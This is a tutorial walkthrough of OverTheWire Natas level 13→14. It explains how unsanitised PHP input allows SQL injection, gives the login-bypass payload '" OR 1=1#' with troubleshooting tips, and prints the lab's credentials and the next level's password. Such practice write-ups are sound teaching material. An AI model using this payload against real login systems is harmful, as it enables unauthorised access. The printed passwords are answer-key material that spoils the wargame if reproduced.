---
title: "OverTheWire Natas — Level 13 → 14"
description: "A step by step tutorial for OverTheWire Natas Level 13 → 14."
pubDate: "2024-03-09"
slug: "overTheWire-Natas-Level-13-to-14"
category: "Web"
series: "natas"
seriesOrder: 14
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "sql-injection", "auth-bypass"]
officialUrl: "https://overthewire.org/wargames/natas/natas14.html"
comments: true
readingTime: 2
---

## Login

URL: <http://natas14.natas.labs.overthewire.org>  
Credentials: **natas14: z3UYcr4v4uBpeX8f7EZbMHlzK4UR2XtQ**

```bash
# Using curl (optional):
curl -u natas14:z3UYcr4v4uBpeX8f7EZbMHlzK4UR2XtQ http://natas14.natas.labs.overthewire.org/
````

---

## Task

This level provides a **login form** backed by a MySQL database. Looking at the source code reveals that user input is directly concatenated into a SQL query without sanitization.

---

## A little bit of Theory

Source snippet:

```php
$query = "SELECT * from users where username=\"".$_REQUEST["username"]."\" and password=\"".$_REQUEST["password"]."\"";
```

Problems here:

* Inputs are **not sanitized or parameterized**.
* This enables **SQL Injection** — malicious SQL in the `username` or `password` fields can alter query logic.

Example:

```sql
SELECT * FROM users WHERE username="user" AND password="pass"
```

If we inject into `username` with:

```
" OR 1=1#
```

The resulting query becomes:

```sql
SELECT * FROM users WHERE username="" OR 1=1# " AND password="pass"
```

* `OR 1=1` is always true.
* `#` starts a comment, ignoring the rest.
* The query now **always returns rows**, bypassing authentication.

---

## Solution

1. **Open the login form**
   ![form](/assets/images/natas/level-13-to-14/form.jpg)

2. **Inject into the username field**

   ```
   " OR 1=1#
   ```

   Password field can be anything (`abc`, `test`, doesn’t matter).

3. **Submit**

   The query is forced true, and you get:

   ```
   Successful login! The password for natas15 is SdqIqBsFcz3yotlNYErZSZwblkm0lrvx
   ```

   ![success](/assets/images/natas/level-13-to-14/success.jpg)

---

## Password

```
SdqIqBsFcz3yotlNYErZSZwblkm0lrvx
```

---

**Troubleshooting**

* Still getting “Access denied”? → Double-check you typed the injection correctly, including quotes, spaces, and `#`.
* Query error? → Some shells auto-escape characters. Always inject directly in the **web form** (or URL encode if testing via curl).
* Blank page? → Try adding extra spaces after `#` so the comment consumes the remainder of the query.

---

**Congrats 🎉** You just performed a classic SQL Injection to bypass login and dumped the password for **natas15**. Next up is a trickier blind SQLi challenge.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

